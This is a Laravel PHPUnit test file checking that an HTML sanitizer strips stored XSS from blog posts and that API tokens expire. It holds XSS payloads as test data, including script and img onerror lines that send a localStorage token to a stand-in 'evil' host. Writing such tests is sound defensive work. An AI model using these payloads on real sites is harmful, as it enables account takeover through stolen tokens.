<?php

namespace Tests\Feature;

use App\Models\BlogPost;
use App\Models\User;
use App\Support\HtmlSanitizer;
use Illuminate\Support\Carbon;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\TestCase;

/**
 * SEC-08: article HTML is sanitized when saved, and API tokens expire.
 */
class StoredXssAndTokenExpiryTest extends TestCase
{
    public static function payloads(): array
    {
        return [
            'script tag' => ['<p>hi</p><script>fetch("//evil?"+localStorage.raseel_token)</script>', ['<script', 'localStorage']],
            'img onerror' => ['<img src="x" onerror="alert(1)">', ['onerror', 'alert(']],
            'javascript: link' => ['<a href="javascript:alert(1)">click</a>', ['javascript:']],
            'svg onload' => ['<svg onload="alert(1)"></svg>', ['<svg', 'onload']],
            'iframe' => ['<iframe src="https://evil.example"></iframe>', ['<iframe']],
            'inline style' => ['<p style="background:url(javascript:alert(1))">x</p>', ['style=', 'javascript:']],
        ];
    }

    #[DataProvider('payloads')]
    public function test_sanitizer_strips_dangerous_markup(string $html, array $forbidden): void
    {
        $clean = HtmlSanitizer::clean($html);

        foreach ($forbidden as $needle) {
            $this->assertStringNotContainsStringIgnoringCase($needle, $clean);
        }
    }

    public function test_sanitizer_keeps_normal_article_formatting(): void
    {
        $html = '<h2>عنوان</h2><p><strong>نص</strong> <em>مائل</em></p><ul><li>بند</li></ul><a href="https://raseel.example">رابط</a>';
        $clean = HtmlSanitizer::clean($html);

        foreach (['<h2>عنوان</h2>', '<strong>نص</strong>', '<em>مائل</em>', '<li>بند</li>', 'href="https://raseel.example"'] as $kept) {
            $this->assertStringContainsString($kept, $clean);
        }
    }

    public function test_content_editor_cannot_store_a_script_through_the_api(): void
    {
        $editor = User::where('role', 'content_editor')->firstOrFail();
        $post = BlogPost::firstOrFail();

        $this->actingAs($editor, 'sanctum')->putJson("/api/v1/admin/blog-posts/{$post->id}", [
            'content_ar' => '<p>مرحبا</p><img src=x onerror="fetch(\'//evil?t=\'+localStorage.raseel_token)">',
            'content_en' => '<script>alert(1)</script><p>Hello</p>',
        ])->assertOk();

        $post->refresh();
        $this->assertStringNotContainsString('onerror', $post->content_ar);
        $this->assertStringNotContainsString('<script', $post->content_en);
        $this->assertStringContainsString('<p>مرحبا</p>', $post->content_ar);

        $this->getJson("/api/v1/blog-posts/{$post->slug}")
            ->assertOk()
            ->assertDontSee('onerror', false)
            ->assertDontSee('<script', false);
    }

    public function test_tokens_have_an_expiry_configured(): void
    {
        $this->assertIsInt(config('sanctum.expiration'));
        $this->assertGreaterThan(0, config('sanctum.expiration'));
    }

    public function test_token_stops_working_after_expiry(): void
    {
        $user = User::where('role', 'super_admin')->firstOrFail();
        $token = $user->createToken('test')->plainTextToken;

        $this->withToken($token)->getJson('/api/v1/auth/me')->assertOk();

        Carbon::setTestNow(now()->addMinutes(config('sanctum.expiration') + 1));
        $this->app['auth']->forgetGuards();

        $this->withToken($token)->getJson('/api/v1/auth/me')->assertStatus(401);

        Carbon::setTestNow();
    }
}
